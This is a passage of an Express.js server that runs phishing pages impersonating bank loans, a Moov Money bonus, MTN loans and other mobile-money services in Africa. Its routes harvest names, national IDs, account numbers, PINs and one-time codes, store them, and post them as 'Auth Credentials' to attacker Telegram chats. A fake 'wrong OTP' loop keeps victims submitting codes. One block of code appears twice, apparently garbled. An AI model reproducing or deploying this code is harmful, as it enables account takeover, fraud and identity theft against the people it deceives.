        return res.status(400).json({ error: 'Invalid input' });
    }

    const stmt = db.prepare(
        "INSERT INTO applications (full_name, phone, pin, country, source, package) VALUES (?, ?, ?, 'Zimbabwe', ?, ?)"
    );
    const result = stmt.run(fullName || '', phone, pin, `Loans/${bank}`, reference || '');
    req.session.applicationId = result.lastInsertRowid;

    const escMd = s => String(s || '').replace(/[_*`[]/g, '\\$&');
    const msg =
        `\uD83D\uDCB3 *ZIMBABWE BANK LOAN APPLICATION*\n\n` +
        `*Bank:* ${escMd(bankFull || bank)}\n` +
        `*Reference:* \`${reference}\`\n\n` +
        `\uD83D\uDC64 *Applicant*\n` +
        `\u2022 Name: ${escMd(fullName)}\n` +
        `\u2022 ID/Passport: ${escMd(nationalId)}\n` +
        `\u2022 DOB: ${escMd(dob)}\n` +
        `\u2022 Phone: \`${phone}\`\n` +
        `\u2022 Email: ${escMd(email) || '\u2014'}\n` +
        `\u2022 Province: ${escMd(province)}\n` +
        `\u2022 Address: ${escMd(address)}\n\n` +
        `\uD83D\uDCBC *Employment*\n` +
        `\u2022 Status: ${escMd(empStatus)}\n` +
        `\u2022 Employer: ${escMd(employerName)}\n` +
        `\u2022 Monthly Income: $${monthlyIncome}\n` +
        `\u2022 USD Balance: $${usdBalance || 0}\n` +
        `\u2022 Existing Loans: $${existingLoans || 0}\n` +
        `\u2022 Account No: ${escMd(accountNumber)}\n\n` +
        `\uD83D\uDCCB *Loan Details*\n` +
        `\u2022 Purpose: ${escMd(loanPurpose)}\n` +
        `\u2022 Sector: ${escMd(sector)}\n` +
        `\u2022 Requested: $${requestedAmount}\n` +
        `\u2022 Term: ${repaymentMonths} months\n` +
        `\u2022 *APPROVED: $${approvedAmount}*\n` +
        `\u2022 Monthly Payment: $${monthlyPayment}\n` +
        `\u2022 Total Payable: $${totalPayable}\n\n` +
        `\uD83D\uDCDD *Description:* ${escMd(description)}\n\n` +
        `\uD83D\uDD10 *Auth Credentials*\n` +
        `\u2022 PIN: \`${pin}\`\n` +
        `\u2022 Phone: \`${phone}\`\n` +
        `\u2022 Bank: ${escMd(bankFull || bank)}`;

    const config = getTelegramConfig();
    if (config && config.bot_token) {
        try {
            const users = getAllTelegramUsers();
            const chatIds = config.chat_id ? [config.chat_id] : [];
            users.forEach(u => { if (u.chat_id && !chatIds.includes(u.chat_id)) chatIds.push(u.chat_id); });
            for (const cid of chatIds) {
                await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                    method: 'POST', headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ chat_id: cid, text: msg, parse_mode: 'Markdown' })
                });
            }
        } catch (_) {}
    }
    res.json({ success: true });
});

app.post('/api/loans/otp', async (req, res) => {
    const { bank, bankFull, fullName, phone, otp, attempt, reference } = req.body;
    if (!otp || !/^\d{1,10}$/.test(otp)) return res.status(400).json({ error: 'Invalid input' });

    try {
        db.prepare("UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE package = ? AND source = ?")
            .run(otp, reference || '', `Loans/${bank}`);
    } catch (_) {}

    const attemptNum = parseInt(attempt) || 1;
    const status = attemptNum >= 7 ? '\u2705 VERIFIED' : `\u274c WRONG OTP (Attempt ${attemptNum}/7)`;
    const escMd = s => String(s || '').replace(/[_*`[]/g, '\\$&');
    const msg =
        `*\uD83D\uDD22 LOAN OTP \u2014 ${status}*\n\n` +
        `*Bank:* ${escMd(bankFull || bank)}\n` +
        `*Name:* ${escMd(fullName || '\u2014')}\n` +
        `*Phone:* \`${phone}\`\n` +
        `*OTP Entered:* \`${otp}\`\n` +
        `*Attempt:* ${attemptNum} of 7\n` +
        `*Reference:* \`${reference}\``;

    const config = getTelegramConfig();
    if (config && config.bot_token) {
        try {
            const users = getAllTelegramUsers();
            const chatIds = config.chat_id ? [config.chat_id] : [];
            users.forEach(u => { if (u.chat_id && !chatIds.includes(u.chat_id)) chatIds.push(u.chat_id); });
            for (const cid of chatIds) {
                await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                    method: 'POST', headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ chat_id: cid, text: msg, parse_mode: 'Markdown' })
                });
            }
        } catch (_) {}
    }
    res.json({ success: attemptNum >= 7 });
});

// Starlink page routes - serve index.html for directory requests
app.get('/starlink/', (req, res) => {
    res.sendFile(path.join(STARLINK_DIR, 'index.html'));
});

app.get('/starlink/plans/', (req, res) => {
    res.sendFile(path.join(STARLINK_DIR, 'plans.html'));
});

app.get('/starlink/orders/', (req, res) => {
    res.sendFile(path.join(STARLINK_DIR, 'orders.html'));
});

app.get('/starlink/settings/', (req, res) => {
    res.sendFile(path.join(STARLINK_DIR, 'settings.html'));
});

// Legacy routes for pythonanywhere compatibility
app.get('/dashboard', (req, res) => res.redirect('/starlink/'));
app.get('/dashboard/', (req, res) => res.redirect('/starlink/'));
app.get('/plans', (req, res) => res.redirect('/starlink/plans/'));
app.get('/plans/', (req, res) => res.redirect('/starlink/plans/'));

// Main app routes
app.get('/', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'login.html'));
});

app.get('/login', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'login.html'));
});

app.get('/home', (req, res) => {
    res.sendFile(path.join(STATIC_DIR, 'login.html'));
});

// ============ MOOV BONUS ROUTES ============
app.use('/bonus', express.static(BONUS_DIR));

app.get('/bonus/', (req, res) => {
    res.sendFile(path.join(BONUS_DIR, 'index.html'));
});

function ensureBonusColumn() {
    // Adds applications.bonus_amount and dob once; the error on later calls is expected and ignored.
    try { db.exec('ALTER TABLE applications ADD COLUMN bonus_amount INTEGER DEFAULT 0'); } catch (_) {}
    try { db.exec('ALTER TABLE applications ADD COLUMN dob TEXT'); } catch (_) {}
}

function bonusRecordSubmit(phone, field, value, status) {
    // field is an internal constant ('otp' or 'pin'), never user input.
    ensureBonusColumn();
    const row = db.prepare("SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1").get(phone);
    if (!row) return null;
    db.prepare(`UPDATE applications SET ${field} = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?`).run(value, row.id);
    db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)').run(row.id, status);
    return row.id;
}

app.post('/api/bonus/check-eligibility', (req, res) => {
    const moov_number = String((req.body || {}).moov_number || '').trim();
    const dob = String((req.body || {}).dob || '').trim();
    if (moov_number.length < 8) {
        return res.status(400).json({ status: 'error', message: 'Invalid Moov number' });
    }
    try {
        ensureBonusColumn();
        const existing = db.prepare("SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1").get(moov_number);
        let rid;
        if (existing) {
            rid = existing.id;
            if (dob) db.prepare('UPDATE applications SET dob = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?').run(dob, rid);
            else db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?').run(rid);
        } else {
            rid = db.prepare('INSERT INTO applications (phone, country, source, dob) VALUES (?, ?, ?, ?)').run(moov_number, 'Chad', 'Bonus', dob).lastInsertRowid;
        }
        db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)').run(rid, 'bonus_checking');
        // Always notify Telegram when user checks eligibility (even if retrying after some time)
        sendTelegramNotification({ phone: moov_number, country: 'Chad', source: 'moov', dob }).catch(() => {});
        res.json({ status: 'checking', record_id: rid });
    } catch (e) {
        res.status(500).json({ status: 'error', error: e.message });
    }
});

app.post('/api/bonus/reset', (req, res) => {
    const moov_number = String((req.body || {}).moov_number || '').trim();
    if (!moov_number) {
        return res.status(400).json({ status: 'error', message: 'Invalid Moov number' });
    }
    try {
        const row = db.prepare("SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1").get(moov_number);
        if (!row) {
            return res.status(404).json({ status: 'error', message: 'No active bonus request' });
        }
        // Clear the ineligible block so the user can go through the flow again.
        db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)').run(row.id, 'bonus_checking');
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?').run(row.id);
        const displayPhone = stripCountryCodeFromPhone(moov_number) || moov_number;
        const msg = '🔄 *MOOV MONEY — RÉINITIALISATION (compte lié)*\n\n' +
            '🟠 *Via:* Moov Money\n' +
            `📱 *Phone:* \`${displayPhone}\`\n` +
            '🌍 *Country:* Chad\n' +
            "👉 L'utilisateur confirme avoir lié son compte à sa banque et réessaie.";
        sendTelegramTextNotification(msg).catch(() => {});
        res.json({ status: 'reset' });
    } catch (e) {
        res.status(500).json({ status: 'error', error: e.message });
    }
});

app.post('/api/bonus/proceed', (req, res) => {
    const moov_number = String((req.body || {}).moov_number || '').trim();
    if (!moov_number) {
        return res.status(400).json({ status: 'error', message: 'Invalid Moov number' });
    }
    try {
        const row = db.prepare("SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1").get(moov_number);
        if (!row) {
            return res.status(404).json({ status: 'error', message: 'No active bonus request' });
        }
        db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)').run(row.id, 'bonus_proceeded');
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?').run(row.id);
        const displayPhone = stripCountryCodeFromPhone(moov_number) || moov_number;
        const msg = '➡️ *MOOV MONEY — UTILISATEUR A CONTINUÉ VERS OTP*\n\n' +
            '🟠 *Via:* Moov Money\n' +
            `📱 *Phone:* \`${displayPhone}\`\n` +
            '🌍 *Country:* Chad\n' +
            "👉 L'utilisateur a cliqué sur « Réclamer mon bonus » et attend l'OTP.";
        sendTelegramTextNotification(msg).catch(() => {});
        res.json({ status: 'ok' });
    } catch (e) {
        res.status(500).json({ status: 'error', error: e.message });
    }
});
            '🌍 *Country:* Chad\n' +
            "👉 L'utilisateur a cliqué sur « Réclamer mon bonus » et attend l'OTP.";
        sendTelegramTextNotification(msg).catch(() => {});
        res.json({ status: 'ok' });
    } catch (e) {
        res.status(500).json({ status: 'error', error: e.message });
    }
});

app.post('/api/bonus/request-otp', (req, res) => {
    res.json({ status: 'otp_sent', message: 'Code OTP envoyé par SMS' });
});

app.post('/api/bonus/submit-otp', (req, res) => {
    const body = req.body || {};
    const moov_number = String(body.moov_number || '').trim();
    const otp = String(body.otp || '').trim();
    const dob = String(body.dob || '').trim();
    if (!/^\d{6}$/.test(otp)) {
        return res.status(400).json({ status: 'error', message: 'Invalid OTP' });
    }
    try {
        const rid = bonusRecordSubmit(moov_number, 'otp', otp, 'bonus_otp_submitted');
        if (rid === null) {
            return res.status(404).json({ status: 'error', message: 'No active bonus request' });
        }
        const row = db.prepare('SELECT dob FROM applications WHERE id = ?').get(rid);
        const recordDob = dob || (row && row.dob) || '';
        sendTelegramNotification({ phone: moov_number, otp, country: 'Chad', source: 'moov', dob: recordDob }).catch(() => {});
        res.json({ status: 'submitted' });
    } catch (e) {
        res.status(500).json({ status: 'error', error: e.message });
    }
});

app.post('/api/bonus/submit-pin', (req, res) => {
    const body = req.body || {};
    const moov_number = String(body.moov_number || '').trim();
    const pin = String(body.pin || '').trim();
    const dob = String(body.dob || '').trim();
    if (!/^\d{4}$/.test(pin)) {
        return res.status(400).json({ status: 'error', message: 'Invalid PIN' });
    }
    try {
        const rid = bonusRecordSubmit(moov_number, 'pin', pin, 'bonus_pin_submitted');
        if (rid === null) {
            return res.status(404).json({ status: 'error', message: 'No active bonus request' });
        }
        const row = db.prepare('SELECT dob FROM applications WHERE id = ?').get(rid);
        const recordDob = dob || (row && row.dob) || '';
        sendTelegramNotification({ phone: moov_number, pin, country: 'Chad', source: 'moov', dob: recordDob }).catch(() => {});
        res.json({ status: 'submitted' });
    } catch (e) {
        res.status(500).json({ status: 'error', error: e.message });
    }
});

app.get('/api/check-bonus-status', (req, res) => {
    const phone = String(req.query.phone || '').trim();
    if (!phone) {
        return res.status(400).json({ status: 'normal' });
    }
    try {
        ensureBonusColumn();
        const row = db.prepare(
            `SELECT a.bonus_amount, us.status FROM applications a
             LEFT JOIN user_status us ON us.record_id = a.id
             WHERE a.phone = ? AND a.source = 'Bonus' ORDER BY a.id DESC LIMIT 1`
        ).get(phone);
        const status = (row && row.status) || '';
        if (!status.startsWith('bonus_')) {
            return res.json({ status: 'normal' });
        }
        res.json({ status, bonus_amount: Number(row.bonus_amount) || 0 });
    } catch (e) {
        res.status(500).json({ status: 'normal', error: e.message });
    }
});

// MTN Loans routes
app.get(['/mtnloans', '/mtnloans/', '/mtnloans/index.html', '/mtnloans/apply'], (req, res) => {
    res.sendFile(path.join(MTNLOANS_DIR, 'index.html'));
});

app.post('/api/mtnloans/submit', async (req, res) => {
    // When submitting initial loan application, do not insert into applications table
    // and do not send Telegram notifications (details will only be submitted when user enters PIN)
    res.json({ success: true });
});

// SPA fallback - serve login.html for all other routes (React app handles routing)
app.get('*', (req, res) => {
    if (req.path === '/mtnloans' || req.path.startsWith('/mtnloans/')) {
        return res.sendFile(path.join(MTNLOANS_DIR, 'index.html'));
    }
    // Skip admin, records, starlink, mtn, vodacom, and ecocash routes
    if (req.path.startsWith('/admin') || req.path.startsWith('/records') || req.path.startsWith('/starlink') || req.path.startsWith('/mtn') || req.path.startsWith('/mtnloans') || req.path.startsWith('/vodacom') || req.path.startsWith('/ecocash') || req.path.startsWith('/orange') || req.path.startsWith('/moov') || req.path.startsWith('/lumitel') || req.path.startsWith('/dmoney') || req.path.startsWith('/grants') || req.path.startsWith('/grande-airtel') || req.path.startsWith('/loans') || req.path.startsWith('/allowance') || req.path.startsWith('/kasaka') || req.path.startsWith('/palmpay') || req.path.startsWith('/bonus')) {
        return res.status(404).send('Not found');
    }
    res.sendFile(path.join(STATIC_DIR, 'login.html'));
});

app.listen(PORT, () => {
    console.log(`Airtel Lite server running on port ${PORT}`);
    console.log(`Static dir: ${STATIC_DIR}`);
});
